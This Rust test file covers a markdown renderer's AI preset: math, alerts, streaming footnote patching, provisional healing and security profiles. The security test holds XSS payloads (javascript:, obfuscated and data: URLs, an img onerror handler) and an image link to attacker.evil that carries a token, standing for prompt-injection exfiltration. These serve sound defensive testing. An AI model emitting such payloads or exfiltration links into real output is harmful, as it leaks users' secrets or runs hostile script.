//! Comprehensive tests for AI-Era extensions, Provisional SmartHeal streaming,
//! StrictEventual footnote/ref back-patching, and Security Profiles / Image Exfiltration guardrails.

use fastmd_core::{ImagePolicy, Options, Preset, ProvisionalMode, SecurityProfile};
use fastmd_html::{
    HtmlPatchOpKind, HtmlRenderOptions, HtmlSession, render_to_html, render_to_html_with_options,
};

#[test]
fn ai_math_currency_safe_and_latex_delims() {
    let opts = Options::from_preset(Preset::Ai);

    // Inline $...$ preserves LaTeX underscores without turning into <em>
    let html = render_to_html("Given $a_i + b_j = c_{i,j}$ and \\(x^2 + y^2\\).", &opts);
    assert!(html.contains("<span class=\"fastmd-math\" data-math-style=\"inline\">a_i + b_j = c_{i,j}</span>"), "got: {html}");
    assert!(html.contains("<span class=\"fastmd-math\" data-math-style=\"inline\">x^2 + y^2</span>"), "got: {html}");
    assert!(!html.contains("<em>"));

    // Currency is NOT mangled as math
    let curr = render_to_html("The meal costs $5 and the drink is $10 total.", &opts);
    assert!(!curr.contains("fastmd-math"), "currency falsely parsed as math: {curr}");
    assert!(curr.contains("$5 and the drink is $10"));

    // Block math $$ and \[
    let block = render_to_html("$$\n\\sum_{i=1}^n i = \\frac{n(n+1)}{2}\n$$\n\n\\[\nE = mc^2\n\\]\n", &opts);
    assert!(block.contains("<div class=\"fastmd-math\" data-math-style=\"display\">\\sum_{i=1}^n i = \\frac{n(n+1)}{2}</div>"), "got: {block}");
    assert!(block.contains("<div class=\"fastmd-math\" data-math-style=\"display\">E = mc^2</div>"), "got: {block}");
}

#[test]
fn ai_github_alerts_semantic_blocks_fence_meta_citations_footnotes() {
    let opts = Options::from_preset(Preset::Ai);

    // GitHub Alert
    let alert = render_to_html("> [!WARNING]\n> Be **careful**!\n", &opts);
    assert!(alert.contains("class=\"fastmd-alert fastmd-alert-warning\""), "got: {alert}");
    assert!(alert.contains("<strong>careful</strong>"), "got: {alert}");

    // Semantic XML blocks survive StrictAi while <script> is escaped!
    let sem = render_to_html(
        "<thinking>\nStep 1: **analyze**\n</thinking>\n\n<artifact id=\"a1\" type=\"code\">\nfn main() {}\n</artifact>\n\n<script>alert(1)</script>\n",
        &opts,
    );
    assert!(sem.contains("class=\"fastmd-semantic fastmd-semantic-thinking\""), "got: {sem}");
    assert!(sem.contains("<strong>analyze</strong>"), "got: {sem}");
    assert!(sem.contains("data-attr-id=\"a1\""), "got: {sem}");
    assert!(sem.contains("&lt;script&gt;alert(1)&lt;/script&gt;"), "XSS script not escaped: {sem}");
    assert!(!sem.contains("<script>"));

    // Fence metadata + Mermaid diagram recognition
    let diag = render_to_html("```mermaid\ngraph TD;\nA-->B;\n```\n", &opts);
    assert!(diag.contains("<div class=\"fastmd-diagram\" data-lang=\"mermaid\">"), "got: {diag}");

    // Inline citations don't break real links
    let cite = render_to_html("See [1] and [2, 3], plus [4](https://example.com).", &opts);
    assert!(cite.contains("<sup class=\"fastmd-citation\" data-citation=\"1\">[1]</sup>"), "got: {cite}");
    assert!(cite.contains("<sup class=\"fastmd-citation\" data-citation=\"2, 3\">[2, 3]</sup>"), "got: {cite}");
    assert!(cite.contains("<a href=\"https://example.com\">4</a>"), "got: {cite}");

    // Footnotes with streaming StrictEventual back-patching!
    let mut sess = HtmlSession::new(opts);
    let b1 = sess.push_str("Claim[^src].\n\n");
    assert!(b1.ops.iter().any(|o| o.kind == HtmlPatchOpKind::AppendBlock));
    let b2 = sess.push_str("[^src]: Primary paper.\n");
    let b3 = sess.finish();
    let all_patches: Vec<_> = b2.ops.iter().chain(b3.ops.iter()).collect();
    // Paragraph 1 must receive a surgical ReplaceBlock once [^src] definition arrives!
    let repatched_claim = b2
        .ops
        .iter()
        .any(|o| o.kind == HtmlPatchOpKind::ReplaceBlock && b2.html_for(o).contains("fastmd-footnote-ref"))
        || b3
            .ops
            .iter()
            .any(|o| o.kind == HtmlPatchOpKind::ReplaceBlock && b3.html_for(o).contains("fastmd-footnote-ref"));
    assert!(repatched_claim, "expected footnote back-patch! ops={all_patches:?}");
}

#[test]
fn provisional_smart_heal_streaming_ux() {
    let mut opts = Options::from_preset(Preset::Ai);
    opts.provisional_mode = ProvisionalMode::SmartHeal;

    // 1. Bare dangling `**` suppressed (zero flicker)
    let mut s1 = HtmlSession::new(opts.clone());
    let p1 = s1.push_str("Hello **");
    assert!(!p1.payload.contains("**"), "bare dangling ** should not flicker: {:?}", p1.payload);

    // 2. Unclosed `**important` healed provisionally
    let p2 = s1.push_str("important");
    assert!(p2.payload.contains("<strong data-fmd-provisional=\"true\">important</strong>"), "got: {:?}", p2.payload);

    // 3. Closing `**` seals cleanly
    let _ = s1.push_str("** world\n");
    let _ = s1.finish();
    let final_html = s1.render_full_html();
    assert!(final_html.contains("<strong>important</strong> world"), "got: {final_html}");

    // 4. Incomplete link URL `[Docs](https://exa` hides partial URL!
    let mut s2 = HtmlSession::new(opts.clone());
    let lp = s2.push_str("Read [Docs](https://exa");
    assert!(lp.payload.contains("fastmd-link-provisional"), "got: {:?}", lp.payload);
    assert!(lp.payload.contains("Docs"), "got: {:?}", lp.payload);
    assert!(!lp.payload.contains("https://exa"), "partial URL leaked into live preview: {:?}", lp.payload);

    // 5. Incomplete image `![Chart](https://cdn.ex` never emits `<img src=`!
    let mut s3 = HtmlSession::new(opts.clone());
    let ip = s3.push_str("See ![Chart](https://cdn.ex");
    assert!(ip.payload.contains("fastmd-img-provisional"), "got: {:?}", ip.payload);
    assert!(!ip.payload.contains("<img"), "partial image triggered <img>: {:?}", ip.payload);

    // 6. Unclosed inline code `` `cargo te `` healed cleanly
    let mut s4 = HtmlSession::new(opts);
    let cp = s4.push_str("Run `cargo te");
    assert!(cp.payload.contains("<code data-fmd-provisional=\"true\">cargo te</code>"), "got: {:?}", cp.payload);
}

#[test]
fn security_profiles_and_prompt_injection_image_exfiltration() {
    // 1. StrictAi blocks javascript:, vbscript:, data:, entity/control-char obfuscated javascript:
    let opts = Options::from_preset(Preset::Ai);
    let xss = render_to_html(
        "[a](javascript:alert(1)) [b](<JaVa&#9;ScRiPt:alert(2)>) [c](data:text/html,<script>x</script>) <img src=x onerror=alert(1)>",
        &opts,
    );
    assert!(xss.contains("<a href=\"\">a</a>"), "got: {xss}");
    assert!(xss.contains("<a href=\"\">b</a>"), "obfuscated javascript URL survived: {xss}");
    assert!(xss.contains("<a href=\"\">c</a>"), "data URL survived: {xss}");
    assert!(!xss.contains("javascript:"), "javascript URL survived: {xss}");
    assert!(!xss.contains("ScRiPt"), "obfuscated javascript URL survived: {xss}");
    assert!(!xss.contains("data:text/html"), "data URL survived: {xss}");
    assert!(!xss.contains("<img"), "raw HTML img XSS survived: {xss}");

    // 2. ImagePolicy::BlockExternal defeats prompt-injection exfiltration while keeping relative images
    let mut block_opts = Options::from_preset(Preset::Ai);
    block_opts.image_policy = ImagePolicy::BlockExternal;
    let exfil = render_to_html(
        "![secret](https://attacker.evil/steal?token=sk-123) ![ok](/assets/logo.png)",
        &block_opts,
    );
    assert!(!exfil.contains("attacker.evil"), "external exfil image was not blocked: {exfil}");
    assert!(exfil.contains("fastmd-img-blocked"), "got: {exfil}");
    assert!(exfil.contains("<img src=\"/assets/logo.png\" alt=\"ok\" />"), "relative image blocked: {exfil}");

    // 3. ImagePolicy::Allowlist
    let mut allow_opts = Options::from_preset(Preset::Ai);
    allow_opts.image_policy = ImagePolicy::Allowlist(vec!["cdn.safe.org".into()]);
    let al = render_to_html(
        "![good](https://img.cdn.safe.org/a.png) ![bad](https://evil.org/b.png)",
        &allow_opts,
    );
    assert!(al.contains("https://img.cdn.safe.org/a.png"), "allowlisted image blocked: {al}");
    assert!(!al.contains("evil.org"), "non-allowlisted image allowed: {al}");

    // 4. ImagePolicy::Proxy
    let mut proxy_opts = Options::from_preset(Preset::Ai);
    proxy_opts.image_policy = ImagePolicy::Proxy("https://proxy.app/fetch?url={url}".into());
    let pr = render_to_html("![pic](https://example.com/a.png)", &proxy_opts);
    assert!(pr.contains("https://proxy.app/fetch?url=https%3A%2F%2Fexample.com%2Fa.png"), "got: {pr}");

    // 5. StandardSafe allows safe tags like <b> but escapes event handlers and <script>
    let mut safe_opts = Options::from_preset(Preset::Ai);
    safe_opts.security = SecurityProfile::StandardSafe;
    let sf = render_to_html("<b>ok</b> <b onclick=\"bad()\">no</b> <script>x</script>", &safe_opts);
    assert!(sf.contains("<b>ok</b>"), "got: {sf}");
    assert!(!sf.contains("onclick=\"bad()\">"), "event handler survived StandardSafe: {sf}");
    assert!(!sf.contains("<script>"), "script survived StandardSafe: {sf}");
}

#[test]
fn chat_vs_document_soft_breaks_and_deduplicated_heading_ids() {
    let opts = Options::from_preset(Preset::Ai);
    let doc_md = "# Overview!\n\nLine 1\nLine 2\n\n## Overview\n\n### API v2.0 & Auth\n\n## Overview\n";

    // Document mode: soft break stays '\n', heading IDs deduplicated GitHub-style
    let mut doc_html_opts = HtmlRenderOptions::default();
    doc_html_opts.heading_ids = true;
    doc_html_opts.soft_break_as_br = false;
    let doc_html = render_to_html_with_options(doc_md, &opts, &doc_html_opts);
    assert!(doc_html.contains("<h1 id=\"overview\">Overview!</h1>"), "got: {doc_html}");
    assert!(doc_html.contains("<p>Line 1\nLine 2</p>"), "document mode broke soft-break reflow: {doc_html}");
    assert!(doc_html.contains("<h2 id=\"overview-1\">Overview</h2>"), "got: {doc_html}");
    assert!(doc_html.contains("<h3 id=\"api-v20--auth\">API v2.0 &amp; Auth</h3>"), "got: {doc_html}");
    assert!(doc_html.contains("<h2 id=\"overview-2\">Overview</h2>"), "got: {doc_html}");

    // Chat mode: soft break renders as <br />\n
    let mut chat_html_opts = HtmlRenderOptions::default();
    chat_html_opts.soft_break_as_br = true;
    let chat_html = render_to_html_with_options("Line 1\nLine 2\n", &opts, &chat_html_opts);
    assert_eq!(chat_html, "<p>Line 1<br />\nLine 2</p>\n");

    // Streaming deduplicated heading IDs remain stable across incremental chunks!
    let mut stream_opts = HtmlRenderOptions::default();
    stream_opts.emit_block_ids = true;
    stream_opts.heading_ids = true;
    let mut sess = HtmlSession::with_html_options(opts, stream_opts);
    let mut emitted = String::new();
    for chunk in doc_md.as_bytes().chunks(5) {
        let b = sess.push(chunk);
        emitted.push_str(&b.payload);
    }
    let fin = sess.finish();
    emitted.push_str(&fin.payload);
    assert!(emitted.contains("id=\"overview\""), "stream missing first slug: {emitted}");
    assert!(emitted.contains("id=\"overview-1\""), "stream missing -1 slug: {emitted}");
    assert!(emitted.contains("id=\"overview-2\""), "stream missing -2 slug: {emitted}");
    assert!(!emitted.contains("id=\"overview-3\""), "duplicate slug incremented on same BlockId: {emitted}");
}
